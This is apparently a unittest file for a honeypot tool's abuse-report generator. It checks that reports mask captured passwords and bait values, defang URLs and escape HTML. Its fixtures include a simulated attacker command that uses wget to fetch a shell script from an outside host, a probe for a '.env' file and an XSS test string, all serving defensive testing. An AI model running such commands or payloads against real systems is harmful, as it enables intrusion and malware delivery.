# 1.2 Abuse report: evidence text for a provider, source ports, hidden values, own address only when set. Made-up data.
import json, time, unittest, urllib.parse
from datetime import datetime, timezone

from tests.helpers import BAIT, app
from tests.test_v0491 import Mem, event
from tests.test_v046 import SettingsKey

IP = "45.10.20.50"


def cow(eid, t, **kw):
    return json.dumps(dict({"eventid": eid, "src_ip": IP, "session": "abcd1234", "timestamp": datetime.fromtimestamp(t, timezone.utc).isoformat()}, **kw))


def can(t, port, sport, ld):
    return json.dumps({"src_host": IP, "src_port": sport, "dst_port": port, "utc_time": datetime.fromtimestamp(t, timezone.utc).strftime("%Y-%m-%d %H:%M:%S.%f"), "logdata": ld})


class Report(Mem):
    def load(self, cowrie=(), canary=(), tail=()):
        rows, _ = app.parse_export("\n".join(["##COWRIE", *cowrie, "##CANARY", *canary, "##ENDLESSH", *tail]), set())
        app.store(self.con, rows)
        app.store_sports(self.con, app.parse_export.sports)
        return app.abuse_report(self.con, IP)

    def test_evidence_ports_and_hidden_values(self):
        t = time.time() - 3600
        bait = BAIT["mysql_backup"]
        out = self.load([cow("cowrie.session.connect", t, protocol="ssh", src_port=51234, dst_port=2222),
                         cow("cowrie.login.success", t + 1, username="root", password="Secret-pw-1"),
                         cow("cowrie.command.input", t + 2, input="wget http://198.51.100.9/x.sh\nHello fake@victim.org " + bait)],
                        [can(t + 3, 21, 40001, {"USERNAME": "ftpuser", "PASSWORD": "Secret-pw-2"}),
                         can(t + 4, 80, 40002, {"PATH": "/.env?h=203.0.113.250", "HP_REPLY": "env"})])
        self.assertIn(IP + ":51234  ssh  command: wget hxxp://198.51.100.9/x.sh\\x0aHello [mail] [hidden]", out)
        self.assertIn(IP + ":40001  ftp  login attempt, user=ftpuser password=[hidden]", out)
        self.assertIn(":40002  http  GET /.env?h=[self]\n", out)
        for hidden in ("Secret-pw", bait, "http://", "[reply", "203.0.113.250", "Target address"):
            self.assertNotIn(hidden, out)
        app.set_meta(self.con, "report_ip", "192.0.2.77")
        self.assertIn("Target address: 192.0.2.77", app.abuse_report(self.con, IP))

    def test_forgeable_traffic_is_no_evidence(self):
        t = time.time() - 60
        self.assertIsNone(self.load(canary=[can(t, 161, 999, {"REQUESTS": ["1.3.6"]}), can(t, 22, 998, {"PROTO": "TCP", "SYN": ""})]))

    def test_tarpit_port_and_start(self):
        t = int(time.time()) - 600
        z = datetime.fromtimestamp(t, timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000Z")
        out = self.load(tail=["%s CLOSE host=%s port=45555 fd=5 time=100.000 bytes=10" % (z, IP)])
        self.assertIn(datetime.fromtimestamp(t, timezone.utc).strftime("%Y-%m-%d %H:%M:%S") + "  " + IP + ":45555  ssh  connection closed, held for 100 s", out)

    def test_codex_120_hidden_values(self):
        t, bait = time.time() - 600, BAIT["mysql_backup"]
        for i, b in enumerate(("bob / Secret / pw", " / Secret / pw", "relay: x / Secret", '{"a / Secret', "GET x / Secret")):
            self.assertNotIn("Secret", app.rep_canary("ftp", b), i)
        self.assertNotIn("Secret", app.rep_canary("redis", json.dumps({"ARGS": "Secret", "CMD": "AUTH"})))
        self.assertEqual(app.rep_canary("http", "POST /login?user=a&password=Secret (200)  body: pw=Secret  \u00b7 Mozilla"), "POST /login?user=a&password=[hidden] (200)")
        enc = "".join("%%%02x" % ord(c) for c in bait)
        for v in (bait.upper(), enc, enc.upper(), "x " + bait[:12] + "…", "cat " + bait[:9]):
            out = app.rep_text(v)
            self.assertIn("[hidden]", out)
            self.assertNotIn(bait[:6].lower(), out.lower())
        self.assertEqual(app.rep_text("VICTIM.example"), "[self]")
        self.assertEqual(app.rep_text("ftp://a.b/x mailto:örjan@ex.org HTTPS://c.d"), "ftp[:]//a.b/x mailto[:][mail] hxxpS://c.d")

    def test_codex_120_evidence(self):
        t = time.time() - 600
        self.assertIsNone(self.load(canary=[can(t, 1161, 9, {"REQUESTS": ["1.3"]})]))          # SNMP on another port
        self.assertIn("scanned", self.load(canary=[can(t, 80, 5, {"PATH": "/", "USERAGENT": "x login attempt, user"})]))
        # two addresses with one session id: the port belongs to its own address
        app.store(self.con, [("p1", t, "45.10.20.60", "cowrie", "connect", "dup", "ssh", "22"), ("p2", t, IP, "cowrie", "connect", "dup", "ssh", "22"),
                             ("p3", t + 1, IP, "cowrie", "cmd", "dup", "id", None)])
        app.store_sports(self.con, [(1111, "p1"), (2222, "p2")])
        self.assertIn(IP + ":2222  ssh  command: id", app.abuse_report(self.con, IP))
        long = ([], [(1.0, "å" * 900)], ["x"])
        self.assertLessEqual(len(app.report_mailto("a@example.net", IP, long)), app.REPORT_MAILTO)

    def test_a_scan_is_not_called_an_attack(self):
        t = time.time() - 60
        self.assertIn("scanned my server", self.load(canary=[can(t, 80, 5, {"PATH": "/"})]))
        out = self.load(canary=[can(t + i, 5900, 6, {"VNC Password": app.VNC_UNKNOWN}) for i in range(1, 9)])
        self.assertIn("attacked my server", out)
        self.assertEqual(out.count("vnc  login attempt, password=[unknown]"), 3)

    def test_bad_ports_and_resent_lines(self):
        for bad in (None, 0, 70000, True, 1.5, "x", [1], "99999999"):
            self.assertIsNone(app.source_port(json.dumps({"src_port": bad}), "connect"))
        t = time.time() - 60
        line = cow("cowrie.session.connect", t, protocol="ssh", src_port=1234)
        rows, _ = app.parse_export("##COWRIE\n" + line, set())
        app.store(self.con, rows)                                 # stored before 1.2: no port yet
        self.load([line])
        self.assertEqual(self.con.execute("SELECT sport FROM events").fetchone()[0], 1234)

    def test_many_events_stay_short(self):
        now = time.time()
        app.store(self.con, [event("c%d" % i, now - i, kind="cmd", a="echo " + "å" * 3000, sid="s1", ip=IP) for i in range(300)])
        out = app.abuse_report(self.con, IP)
        self.assertIn("- command: 300", out)
        self.assertLess(len(out), 6000)


class Web(SettingsKey):
    def get(self, path):
        return self.req("GET", path, headers={"Cookie": self.cookie})

    def test_pages(self):
        con, now = app.connect(), time.time()
        app.store(con, [event("rep-%d" % i, now - i, b="<script>alert(1)</script> / x", ip=IP) for i in range(40)])
        with con:
            con.execute("INSERT OR REPLACE INTO abusecontact VALUES(?,?,?)", (IP, now, "abuse@example.net"))
        r, body = self.get("/ip/%s" % IP)
        self.assertIn("/ip/%s/report" % IP, str(body))
        r, body = self.get("/ip/%s/report" % IP)
        self.assertEqual(r.status, 200)
        self.assertNotIn("<script>alert(1)", str(body))
        href = str(body).split('href="mailto:')[1].split('"')[0]
        self.assertTrue(href.startswith("abuse@example.net?"))
        self.assertLess(len(href), app.REPORT_MAILTO + 100)
        r, body = self.get("/ip/%s/report.txt" % IP)
        self.assertIn("abusix.com/contactdb", str(body))
        self.assertEqual((r.status, r.getheader("Content-Type")), (200, "text/plain; charset=utf-8"))
        self.assertEqual(self.get("/ip/45.10.20.99/report")[0].status, 404)
        self.assertEqual(self.req("GET", "/ip/%s/report.txt" % IP)[0].status, 303 if self.req("GET", "/ips")[0].status == 303 else 302)

    def test_setting(self):
        post = lambda v: self.req("POST", "/settings/abuse", urllib.parse.urlencode({"ip": v}), self.hdr({"Cookie": self.cookie}))
        self.assertEqual(post("<b>")[0].status, 400)
        self.assertIn(post("192.0.2.7, 2001:db8::7")[0].status, (302, 303))
        self.assertEqual(app.report_own(app.connect()), "192.0.2.7, 2001:db8::7")
        post("")
        self.assertEqual(app.report_own(app.connect()), "")


for name in [n for n in dir(SettingsKey) if n.startswith("test_")]:
    setattr(Web, name, None)                                      # only the server setup is borrowed

if __name__ == "__main__":
    unittest.main()
